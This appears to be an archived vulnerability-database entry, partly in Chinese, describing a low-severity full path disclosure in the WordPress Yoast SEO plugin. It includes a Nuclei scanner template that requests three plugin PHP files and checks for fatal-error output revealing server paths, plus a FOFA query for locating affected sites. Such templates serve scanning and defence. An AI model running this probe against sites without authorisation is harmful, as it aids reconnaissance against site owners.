---
title: 'wp-yoast-seo-fpd: WordPress Yoast SEO - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: yoast
product: WordPress Yoast SEO
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-yoast-seo-fpd.yaml
biupoc_url: https://poc.biu.life/ti/eyCla7i6oDH6Kl4280JfT1RQJRJmdZYYUURitYu9m9060GvMq-UgaqCAvb-dG1QpnS5d9J6HkEQK0KHJhANp_1DBwxGh_rSzdK7ZDm1d2MEhtA
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wordpress-seo/yoast-seo-172-full-path-disclosure
- https://patchstack.com/database/wordpress/plugin/wordpress-seo/vulnerability/wordpress-yoast-seo-17-2-1-unauthenticated-full-path-disclosure-vulnerability
- https://wpscan.com/vulnerability/2c3f9038-632d-40ef-a099-6ea202efb550/
- https://www.sentinelone.com/vulnerability-database/cve-2021-25118/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-yoast-seo-fpd.yaml
- https://s4e.io/tools/wordpress-yoast-seo-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-yoast-seo-fpd.yaml
---

# wp-yoast-seo-fpd: WordPress Yoast SEO - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eyCla7i6oDH6Kl4280JfT1RQJRJmdZYYUURitYu9m9060GvMq-UgaqCAvb-dG1QpnS5d9J6HkEQK0KHJhANp_1DBwxGh_rSzdK7ZDm1d2MEhtA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Yoast SEO
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Yoast SEO plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-yoast-seo-fpd

info:
  name: WordPress Yoast SEO - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Yoast SEO plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/wordpress-seo/
  metadata:
    verified: true
    max-request: 3
    vendor: yoast
    product: wordpress-seo
    framework: wordpress
    fofa-query: body="/wp-content/plugins/wordpress-seo/"
  tags: wp,wordpress,wp-plugin,fpd,yoast,seo,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wordpress-seo/src/main.php"
      - "{{BaseURL}}/wp-content/plugins/wordpress-seo/admin/class-admin.php"
      - "{{BaseURL}}/wp-content/plugins/wordpress-seo/inc/class-wpseo-utils.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "/plugins/wordpress-seo"
          - "Uncaught TypeError:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f2a711f297c81d399fcc420ff70eef021c7b9449918c3bdceb2cf0af4aa1ca3b022029fc7bb4a871881873bd16489d0d34be9af2f27eaace4fd46fb1960f3c7d7a81:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-yoast-seo-fpd-wordpress-yoast-seo-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-yoast-seo-fpd-wordpress-yoast-seo-full-path-disclosure.yaml)


## 参考链接

- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wordpress-seo/yoast-seo-172-full-path-disclosure
- https://patchstack.com/database/wordpress/plugin/wordpress-seo/vulnerability/wordpress-yoast-seo-17-2-1-unauthenticated-full-path-disclosure-vulnerability
- https://wpscan.com/vulnerability/2c3f9038-632d-40ef-a099-6ea202efb550/
- https://www.sentinelone.com/vulnerability-database/cve-2021-25118/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-yoast-seo-fpd.yaml
- https://s4e.io/tools/wordpress-yoast-seo-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-yoast-seo-fpd.yaml
